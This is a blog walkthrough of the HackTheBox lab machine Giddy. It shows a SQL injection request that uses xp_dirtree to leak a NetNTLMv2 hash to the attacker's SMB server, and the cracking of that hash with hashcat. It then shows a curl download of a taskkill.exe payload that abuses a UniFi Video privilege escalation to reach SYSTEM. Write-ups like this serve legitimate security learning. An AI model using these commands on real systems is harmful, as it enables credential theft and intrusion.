---
title: "Hackthebox Giddy Walkthrough"
description: "Hackthebox Giddy Walkthrough"
date: 2026-11-19 14:30:11 +0530
categories: [Walkthrough]
tags: [hackthebox,Giddy,Walkthrough,Windows]
image :
    path : /assets/img/giddy/banner.png
---

- Giddy is a Windows Medium Level Machine . a product-search page is injectable , and i abuse `xp_dirtree` to force the SQL service to authenticate to me and capture a NetNTLMv2 hash , crack it , log into PowerShell Web Access as stacy , then exploit an old UniFi Video local privilege escalation to reach SYSTEM .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap shows IIS on 80/443 , RDP , and WinRM . the HTTPS certificate is issued to `PowerShellWebAccessTestWebSite` .

```
$ nmap -sC -sV -p- 10.129.96.140 --min-rate=5000 -oN giddy.nmap

80,443/tcp open  http  Microsoft IIS 10.0
3389/tcp   open  ms-wbt-server
5985/tcp   open  http  Microsoft HTTPAPI ( WinRM )
```

- directory busting finds `/Remote/` ( PowerShell Web Access ) and an `/mvc/` web shop . the shop's `Product.aspx` and `Search.aspx` look like they talk to a database .

![](/assets/img/giddy/20251206211257.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- `Product.aspx?ProductSubCategoryId=` is injectable . sqlmap finds nothing to dump directly , so instead i use `xp_dirtree` to make the SQL service reach out to my SMB server and leak its NetNTLMv2 hash .

```
GET /mvc/Product.aspx?ProductSubCategoryId=18;EXEC('master..xp_dirtree "\\10.10.16.247\loot"');
```

```
$ impacket-smbserver loot .
STACY::GIDDY:4141414141414141:1180c58d...:0101000000000000...
```

- i crack the captured hash with hashcat mode 5600 .

```
$ hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
STACY::GIDDY:...:xNnWo6272k7x
```

- stacy's creds let me log into PowerShell Web Access at `/Remote/` and i land a shell that holds user.txt , although it runs in Constrained Language Mode .

![](/assets/img/giddy/20251206233039.png)

```
PS C:\Users\Stacy\Desktop> $ExecutionContext.SessionState.LanguageMode
ConstrainedLanguage
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- the box runs Ubiquiti UniFi Video , which has a known LPE ( EDB-43390 ) : on start the service tries to run `C:\ProgramData\unifi-video\taskkill.exe` , a file that does not exist , and that directory is writable . so i drop my own `taskkill.exe` there and restart the service .

![](/assets/img/giddy/20251207000131.png)

```
PS C:\ProgramData\unifi-video> curl http://10.10.16.247:8000/taskkill.exe -o taskkill.exe
PS C:\ProgramData\unifi-video> Stop-Service "Ubiquiti UniFi Video" ; Start-Service "Ubiquiti UniFi Video"
```

- the service runs as SYSTEM , so my payload fires back a SYSTEM shell and i read root.txt .

```
C:\ProgramData\unifi-video>whoami
nt authority\system
C:\Users\Administrator\Desktop>type root.txt
```

- Giddy done . a SQL injection turned into a NetNTLMv2 capture with `xp_dirtree` , the cracked hash used on PowerShell Web Access , and a writable UniFi Video service directory abused for SYSTEM .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
